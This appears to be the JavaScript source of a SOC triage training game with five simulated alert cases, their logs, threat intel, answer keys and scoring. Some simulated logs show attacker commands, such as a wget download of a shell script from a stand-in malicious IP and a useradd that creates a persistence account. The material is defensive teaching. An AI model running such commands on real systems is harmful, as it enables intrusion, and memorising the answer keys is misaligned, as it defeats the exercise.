(function(){
'use strict';
var K=window.LK,h=K.h,$=K.$;
var ACT={block_ip:'Block the source IP at the firewall',block_domain:'Block the domain at the web proxy',isolate:'Isolate the affected host from the network',reset_creds:'Force a password reset for the affected account',revoke:'Revoke active sessions and tokens',search_mail:'Search mail logs for other recipients',escalate:'Escalate to Tier 2 / incident response',tune:'Add a tuning note or allow-list entry',close:'Close with documentation, no further response'};
var CLS={tp:'True positive: real malicious activity',btp:'Benign true positive: real activity, but authorised',fp:'False positive: the alert is wrong'};
function L(t,s,m,key){return{t:t,s:s,m:m,key:!!key}}
var CASES=[
{id:'A-1042',sev:'high',title:'SSH brute force followed by a successful login',time:'02:21',asset:'web-01 (10.20.5.12)',source:'SIEM correlation rule',
 desc:'More than 180 failed SSH logins from one external address were followed by a successful login to the same server.',
 logs:[L('01:55:00','cron','CRON[1888]: session opened for user root by (uid=0)'),
  L('02:00:12','auth.log','sshd[2101]: Accepted publickey for ops from 10.20.1.5 port 50011 ssh2 (admin jump host)'),
  L('02:11:03','auth.log','sshd[2210]: Failed password for invalid user admin from 203.0.113.45 port 40122 ssh2'),
  L('02:11:05','auth.log','sshd[2212]: Failed password for invalid user test from 203.0.113.45 port 40128 ssh2'),
  L('02:11:07','auth.log','sshd[2214]: Failed password for root from 203.0.113.45 port 40130 ssh2'),
  L('02:11:09','siem','184 failed logins for 9 usernames from 203.0.113.45 between 02:11 and 02:19',1),
  L('02:19:41','auth.log','sshd[2290]: Accepted password for deploy from 203.0.113.45 port 51822 ssh2',1),
  L('02:19:41','auth.log','pam_unix(sshd:session): session opened for user deploy',0),
  L('02:21:07','sudo','deploy : TTY=pts/0 ; COMMAND=/usr/bin/wget http://198.51.100.99/update.sh',1),
  L('02:21:30','sudo','deploy : TTY=pts/0 ; COMMAND=/usr/sbin/useradd -m svc-backup',1)],
 intel:[{i:'203.0.113.45',ty:'IP address',v:'malicious',d:'Reported for SSH brute force (simulated: 412 reports in 30 days). Not part of any company network.'},
  {i:'198.51.100.99',ty:'IP address',v:'malicious',d:'Serves shell scripts and has been linked to three campaigns (simulated).'},
  {i:'deploy (account)',ty:'Account',v:'info',d:'Service account that normally logs in only from the jump host 10.20.1.5, by key.'}],
 mitre:[['T1110.001','Brute Force: Password Guessing','Credential Access'],['T1078','Valid Accounts','Initial Access'],['T1136.001','Create Account: Local Account','Persistence']],
 ans:{cls:'tp',acts:['block_ip','reset_creds','revoke','isolate','escalate']},
 hint:'Look at what happened right after the failures stopped, and whether the account that logged in normally connects like this.',
 why:'The attacker guessed the password of a service account that should only be used from the jump host, then downloaded a script and created a new local account for persistence. This is a confirmed compromise.',
 rec:'Block 203.0.113.45 and 198.51.100.99, reset the deploy credentials, kill its sessions, isolate web-01 for forensics, remove svc-backup and escalate to incident response.'},
{id:'A-1043',sev:'high',title:'User visited a lookalike login page after a phishing email',time:'09:35',asset:'j.sharma (mailbox and identity)',source:'Proxy and identity alerts',
 desc:'A user entered credentials on a domain that imitates a well-known provider. Minutes later the account signed in from an unfamiliar address.',
 logs:[L('09:05:10','proxy','j.sharma GET https://news.example/ 200'),
  L('09:12:44','mail-gw','Delivered to j.sharma from it-support@micr0soft-security.example, subject "Action required: password expires today" (DKIM: fail)',1),
  L('09:13:02','mail-gw','Same message delivered to 37 other recipients',1),
  L('09:20:18','proxy','j.sharma GET https://login.micr0soft-security.example/auth 200',1),
  L('09:20:41','proxy','j.sharma POST https://login.micr0soft-security.example/auth 200 (form submission)',1),
  L('09:32:09','idp','Sign-in j.sharma from 198.51.100.77: success, device unknown, location not seen before',1),
  L('09:34:55','mailbox','Inbox rule created for j.sharma: forward all mail to an external address',1)],
 intel:[{i:'micr0soft-security.example',ty:'Domain',v:'malicious',d:'Registered 2 days ago and imitates a major brand with a zero in the name (simulated).'},
  {i:'198.51.100.77',ty:'IP address',v:'suspicious',d:'No history in company logs. Hosting provider flagged for proxy services (simulated).'}],
 mitre:[['T1566.002','Phishing: Spearphishing Link','Initial Access'],['T1078','Valid Accounts','Initial Access'],['T1114.003','Email Collection: Email Forwarding Rule','Collection']],
 ans:{cls:'tp',acts:['block_domain','reset_creds','revoke','search_mail','escalate']},
 hint:'Follow the timeline: email, page visit, form submission, then what the account did next.',
 why:'The user submitted credentials to a lookalike page, and the attacker used them within twelve minutes and set up mail forwarding to keep access to the data.',
 rec:'Block the domain, reset the password, revoke sessions, remove the forwarding rule, search for the 37 other recipients and escalate to incident response.'},
{id:'A-1044',sev:'med',title:'Possible port scan against the server subnet',time:'02:04',asset:'10.20.4.20 (target)',source:'Network IDS',
 desc:'One internal host sent SYN packets to 240 ports on a server in 60 seconds. It is Tuesday, 02:04.',
 logs:[L('02:03:12','ids','Possible TCP SYN scan: 10.20.9.50 to 10.20.4.20, 240 ports in 60 s'),
  L('02:03:20','netflow','10.20.9.50 sent 5.1k SYN packets, mostly without completing the handshake'),
  L('02:03:40','cmdb','10.20.9.50 = SEC-SCAN-01, vulnerability scanner, owner: Security team',1),
  L('02:03:41','change','CHG-2041 approved: weekly authenticated vulnerability scan, Tue 02:00 to 04:00, source SEC-SCAN-01',1),
  L('02:03:50','auth','svc-scan authenticated to 10.20.4.20 as expected for CHG-2041',1),
  L('02:04:05','edr','No suspicious processes on 10.20.4.20',0)],
 intel:[{i:'10.20.9.50',ty:'Internal IP',v:'benign',d:'Known asset: the company vulnerability scanner in the security VLAN.'}],
 mitre:[['T1046','Network Service Discovery','Discovery']],
 ans:{cls:'btp',acts:['tune','close']},
 hint:'Check what the source address is in the asset inventory and whether a change is scheduled.',
 why:'The scan is real and the rule fired correctly, but it is an approved scheduled scan from the security team\'s scanner. It is a benign true positive.',
 rec:'Close the alert with the change number as evidence. Add the scanner and its window to the allow-list so it stops generating noise.'},
{id:'A-1045',sev:'high',title:'Regular outbound beaconing from a finance workstation',time:'10:05',asset:'WS-114 (a.thapa)',source:'EDR and proxy analytics',
 desc:'A workstation contacts a rarely seen domain at a steady interval with small identical requests.',
 logs:[L('09:30:12','proxy','WS-114 GET https://intranet.example/ 200'),
  L('09:41:05','dns','WS-114 queried cdn-metrics.example (TXT, then A with TTL 60)',1),
  L('09:41:07','edr','WS-114: winword.exe spawned powershell.exe with an encoded command',1),
  L('09:42:10','proxy','WS-114 POST https://cdn-metrics.example/api/v1/s 200, 312 bytes, UA "Mozilla/5.0 (compatible)"',0),
  L('09:43:11','proxy','WS-114 POST https://cdn-metrics.example/api/v1/s 200, 312 bytes',0),
  L('09:44:09','proxy','WS-114 POST https://cdn-metrics.example/api/v1/s 200, 312 bytes',0),
  L('10:05:00','analytics','24 identical requests to cdn-metrics.example at 60 s intervals (plus or minus 2 s)',1)],
 intel:[{i:'cdn-metrics.example',ty:'Domain',v:'suspicious',d:'First seen 3 days ago with no business use. Resolves to a low-cost hosting provider (simulated).'},
  {i:'WS-114',ty:'Host',v:'info',d:'Finance workstation used by a.thapa. Has access to payment systems.'}],
 mitre:[['T1204.002','User Execution: Malicious File','Execution'],['T1059.001','Command and Scripting Interpreter: PowerShell','Execution'],['T1071.001','Application Layer Protocol: Web Protocols','Command and Control']],
 ans:{cls:'tp',acts:['isolate','block_domain','reset_creds','escalate']},
 hint:'Ask what started the connections, not only how regular they are.',
 why:'Word launching an encoded PowerShell command, followed by machine-like regular check-ins to a new domain, is the pattern of malware beaconing to a command-and-control server.',
 rec:'Isolate WS-114, block the domain, reset the user\'s credentials, collect the PowerShell command and memory for analysis and escalate. Check other hosts that contacted the domain.'},
{id:'A-1046',sev:'low',title:'Impossible travel: Kathmandu then London in 18 minutes',time:'11:21',asset:'a.rai (identity)',source:'Identity provider',
 desc:'The same account signed in from Nepal and then from the United Kingdom 18 minutes apart.',
 logs:[L('11:02:10','idp','Sign-in a.rai from 203.0.113.5 (Kathmandu, NP): success, MFA approved, device LAPTOP-021'),
  L('11:20:44','vpn','VPN session established for a.rai, egress gateway london-vpn-gw (198.51.100.25)',1),
  L('11:20:44','idp','Sign-in a.rai from 198.51.100.25 (London, GB): success, device LAPTOP-021',1),
  L('11:20:45','mdm','LAPTOP-021 is compliant and encrypted. Same device ID as the 11:02 sign-in',1),
  L('11:20:45','idp','MFA satisfied with number match on a.rai\'s registered phone',1),
  L('11:22:00','mailbox','No new inbox rules or unusual mailbox access for a.rai',0)],
 intel:[{i:'198.51.100.25',ty:'IP address',v:'benign',d:'Company VPN egress gateway (london-vpn-gw). Exits traffic from the UK data centre.'},
  {i:'203.0.113.5',ty:'IP address',v:'benign',d:'Residential ISP in Kathmandu. Seen on a.rai\'s previous sign-ins.'}],
 mitre:[],
 ans:{cls:'fp',acts:['tune','close']},
 hint:'Compare the device ID, the MFA result and where the second IP address belongs.',
 why:'The second location is the company VPN\'s London exit, not the user. The device, MFA and mailbox activity all match normal behaviour. The rule misfires on VPN traffic.',
 rec:'Close as a false positive and add the VPN egress ranges to the impossible-travel rule\'s exclusions.'}
];
var pins=[],sels=[],hints=[],res=[],cur=0,tab='ov';
CASES.forEach(function(){pins.push({});sels.push({cls:null,acts:{}});hints.push(0);res.push(null)});

/* ---------- KPIs and queue ---------- */
function kpis(){var done=res.filter(function(r){return r}),avg=done.length?Math.round(done.reduce(function(a,r){return a+r.score},0)/done.length):0;
 var k=$('kpis');k.textContent='';
 [[CASES.length-done.length,'Open alerts'],[done.length,'Resolved'],[done.length?avg+'/100':'n/a','Average score'],[hints.reduce(function(a,b){return a+b},0),'Hints used']].forEach(function(x){k.appendChild(h('div',{'class':'kpi'},[h('b',{},[String(x[0])]),h('span',{},[x[1]])]))})}
function queue(){var q=$('queue');q.textContent='';
 CASES.forEach(function(c,i){var b=h('button',{type:'button','class':'qi','aria-current':i===cur?'true':'false'},[
  h('span',{},[h('span',{'class':'chip '+c.sev},[c.sev==='med'?'medium':c.sev]),res[i]?h('span',{'class':'chip ok'},['resolved '+res[i].score]):h('span',{'class':'chip'},['open'])]),
  h('b',{},[c.title]),h('small',{},[c.id+' · '+c.time+' · '+c.source])]);
  b.addEventListener('click',function(){cur=i;tab='ov';draw()});q.appendChild(b)})}

/* ---------- Workspace ---------- */
function draw(){kpis();queue();var w=$('work'),c=CASES[cur];w.textContent='';
 w.appendChild(h('h2',{style:null,'class':'wt'},[c.title]));
 var tabs=h('div',{'class':'wtabs',role:'group','aria-label':'Case sections'});
 [['ov','Overview'],['lg','Logs ('+Object.keys(pins[cur]).filter(function(k){return pins[cur][k]}).length+' pinned)'],['in','Threat intel'],['rs',res[cur]?'Result':'Respond']].forEach(function(t){
  var b=h('button',{type:'button','aria-pressed':tab===t[0]?'true':'false'},[t[1]]);b.addEventListener('click',function(){tab=t[0];draw()});tabs.appendChild(b)});
 w.appendChild(tabs);
 w.appendChild(tab==='ov'?ov(c):tab==='lg'?lg(c):tab==='in'?intel(c):rs(c))}
function ov(c){var d=h('div');
 d.appendChild(h('div',{'class':'meta'},[h('span',{},['ID '+c.id]),h('span',{},['Raised '+c.time]),h('span',{},['Asset: '+c.asset]),h('span',{},['Source: '+c.source])]));
 d.appendChild(h('p',{},[c.desc]));
 d.appendChild(h('h3',{},['MITRE ATT&CK mapping']));
 d.appendChild(c.mitre.length?h('div',{'class':'mitre'},c.mitre.map(function(m){return h('a',{href:'https://attack.mitre.org/techniques/'+m[0].replace('.','/')+'/',target:'_blank',rel:'noopener noreferrer'},[m[0]+' · '+m[1]+' ('+m[2]+')'])})):h('p',{'class':'note'},['No malicious technique applies if this alert is benign. Decide that from the evidence.']));
 d.appendChild(h('h3',{},['Triage checklist']));
 d.appendChild(h('ol',{'class':'check'},['Is the alert describing something that really happened?','Which asset and which user are involved?','Is the source known, expected or approved?','What happened just before and just after?','Has it spread, or did it cause impact?','Decide the verdict, act, and document.'].map(function(x){return h('li',{},[x])})));
 return d}
function lg(c){var d=h('div'),f=h('input',{'class':'flt',type:'search',placeholder:'Filter logs, for example "failed" or an IP address','aria-label':'Filter logs'}),box=h('div',{'class':'logs'}),rows=[];
 c.logs.forEach(function(l,i){var on=!!pins[cur][i];
  var b=h('button',{type:'button','aria-pressed':on?'true':'false','aria-label':'Pin this log line as evidence',title:'Pin as evidence'},['pin']);
  var r=h('div',{'class':'ll'+(on?' pin':'')},[h('time',{},[l.t]),h('span',{'class':'s'},[l.s]),h('span',{'class':'m'},[l.m]),b]);
  b.addEventListener('click',function(){var v=!pins[cur][i];pins[cur][i]=v;b.setAttribute('aria-pressed',v?'true':'false');r.classList.toggle('pin',v);
   var n=Object.keys(pins[cur]).filter(function(k){return pins[cur][k]}).length;document.querySelectorAll('.wtabs button')[1].textContent='Logs ('+n+' pinned)'});
  rows.push([r,(l.t+' '+l.s+' '+l.m).toLowerCase()]);box.appendChild(r)});
 f.addEventListener('input',function(){var q=f.value.toLowerCase();rows.forEach(function(x){x[0].classList.toggle('hide',x[1].indexOf(q)<0)})});
 d.appendChild(h('p',{'class':'note'},['Pin the lines that prove your verdict. Not every line matters, and some are normal background noise.']));
 d.appendChild(f);d.appendChild(box);return d}
function intel(c){var d=h('div');d.appendChild(h('p',{'class':'note'},['Indicator lookups are simulated for training. Check each one before you decide.']));
 c.intel.forEach(function(x){d.appendChild(h('div',{'class':'ioc'},[h('span',{'class':'chip '+(x.v==='malicious'?'high':x.v==='suspicious'?'med':x.v==='benign'?'ok':'')},[x.v]),h('span',{'class':'chip'},[x.ty]),h('div',{},[h('code',{},[x.i])]),h('p',{},[x.d])]))});return d}

/* ---------- Respond, score, report ---------- */
function rs(c){return res[cur]?result(c):form(c)}
function form(c){var s=sels[cur],d=h('div');
 d.appendChild(h('h3',{},['1. Your verdict']));var o=h('div',{'class':'opts',role:'radiogroup','aria-label':'Verdict'});
 Object.keys(CLS).forEach(function(k){var r=h('input',{type:'radio',name:'cls',value:k});if(s.cls===k)r.checked=true;r.addEventListener('change',function(){s.cls=k});o.appendChild(h('label',{'class':'opt'},[r,h('span',{},[CLS[k]])]))});d.appendChild(o);
 d.appendChild(h('h3',{},['2. Response actions']));var a=h('div',{'class':'opts'});
 Object.keys(ACT).forEach(function(k){var cb=h('input',{type:'checkbox',value:k});if(s.acts[k])cb.checked=true;cb.addEventListener('change',function(){s.acts[k]=cb.checked});a.appendChild(h('label',{'class':'opt'},[cb,h('span',{},[ACT[k]])]))});d.appendChild(a);
 var hb=h('button',{type:'button','class':'btn ghost small'},[hints[cur]?'Hint used':'Show a hint (costs 5 points)']),hp=h('p',{'class':'note'},[hints[cur]?'Hint: '+c.hint:'']);
 hb.addEventListener('click',function(){if(!hints[cur]){hints[cur]=1;kpis()}hb.textContent='Hint used';hp.textContent='Hint: '+c.hint});
 var sb=h('button',{type:'button','class':'btn small'},['Submit verdict']);var msg=h('p',{'class':'note','aria-live':'polite'});
 sb.addEventListener('click',function(){if(!s.cls){msg.textContent='Choose a verdict first.';return}submit(c)});
 d.appendChild(h('div',{'class':'rowbtn'},[sb,hb]));d.appendChild(msg);d.appendChild(hp);return d}
function score(c){var s=sels[cur],keys=[],pn=0;c.logs.forEach(function(l,i){if(l.key){keys.push(i);if(pins[cur][i])pn++}});
 var cl=s.cls===c.ans.cls?40:0;
 var chosen=Object.keys(s.acts).filter(function(k){return s.acts[k]}),good=chosen.filter(function(k){return c.ans.acts.indexOf(k)>-1}).length,bad=chosen.length-good;
 var ac=Math.max(0,Math.round(30*(good-.5*bad)/c.ans.acts.length));
 var ev=keys.length?Math.round(30*pn/keys.length):30;
 var pen=hints[cur]*5,total=Math.max(0,cl+ac+ev-pen);
 return{cl:cl,ac:ac,ev:ev,pen:pen,score:total,chosen:chosen,keys:keys,pn:pn}}
function submit(c){res[cur]=score(c);tab='rs';draw()}
function result(c){var r=res[cur],s=sels[cur],d=h('div',{'class':'res'});
 d.appendChild(h('div',{'class':'big'},[r.score+' / 100']));
 d.appendChild(h('p',{},['Verdict: '+(r.cl?'correct. ':'not quite. ')+'The best answer was "'+CLS[c.ans.cls]+'".']));
 d.appendChild(h('ul',{},[
  h('li',{'class':r.cl?'ok':'no'},['Verdict: '+r.cl+' / 40']),
  h('li',{'class':r.ac>=25?'ok':'no'},['Response actions: '+r.ac+' / 30']),
  h('li',{'class':r.ev>=25?'ok':'no'},['Evidence found: '+r.pn+' of '+r.keys.length+' key lines pinned ('+r.ev+' / 30)']),
  r.pen?h('li',{},['Hint penalty: -'+r.pen]):null]));
 d.appendChild(h('h3',{},['Why']));d.appendChild(h('p',{},[c.why]));
 d.appendChild(h('h3',{},['Your actions']));
 d.appendChild(h('ul',{},r.chosen.length?r.chosen.map(function(k){var ok=c.ans.acts.indexOf(k)>-1;return h('li',{'class':ok?'ok':'no'},[(ok?'Good: ':'Not needed: ')+ACT[k]])}):[h('li',{},['None selected'])]));
 var missed=c.ans.acts.filter(function(k){return !s.acts[k]});
 if(missed.length){d.appendChild(h('p',{},['Missed:']));d.appendChild(h('ul',{},missed.map(function(k){return h('li',{'class':'no'},[ACT[k]])})))}
 var mk=r.keys.filter(function(i){return !pins[cur][i]});
 if(mk.length){d.appendChild(h('p',{},['Key evidence you did not pin:']));d.appendChild(h('ul',{},mk.map(function(i){return h('li',{},[c.logs[i].t+' '+c.logs[i].s+': '+c.logs[i].m])})))}
 d.appendChild(h('h3',{},['Incident report']));
 var txt=report(c);d.appendChild(h('div',{'class':'rep'},[txt]));
 var cp=h('button',{type:'button','class':'btn ghost small'},['Copy report']);cp.addEventListener('click',function(){if(navigator.clipboard)navigator.clipboard.writeText(txt).then(function(){K.toast('Report copied')},function(){K.toast('Copy failed')});else K.toast('Copy is not supported here')});
 var rt=h('button',{type:'button','class':'btn ghost small'},['Try this case again']);rt.addEventListener('click',function(){res[cur]=null;sels[cur]={cls:null,acts:{}};pins[cur]={};hints[cur]=0;tab='ov';draw()});
 d.appendChild(h('div',{'class':'rowbtn'},[cp,rt]));return d}
function report(c){var s=sels[cur],ev=[];c.logs.forEach(function(l,i){if(pins[cur][i])ev.push('  - '+l.t+' '+l.s+': '+l.m)});
 return ['INCIDENT REPORT','Alert: '+c.id+' - '+c.title,'Severity: '+(c.sev==='med'?'medium':c.sev)+'   Asset: '+c.asset,'Verdict: '+CLS[s.cls],'',
  'Summary:',c.why,'','Evidence:',ev.length?ev.join('\n'):'  (none pinned)','',
  'MITRE ATT&CK: '+(c.mitre.length?c.mitre.map(function(m){return m[0]+' '+m[1]}).join('; '):'none observed'),'',
  'Actions taken: '+(Object.keys(s.acts).filter(function(k){return s.acts[k]}).map(function(k){return ACT[k]}).join('; ')||'none'),'','Recommendation:',c.rec].join('\n')}
draw();
})();
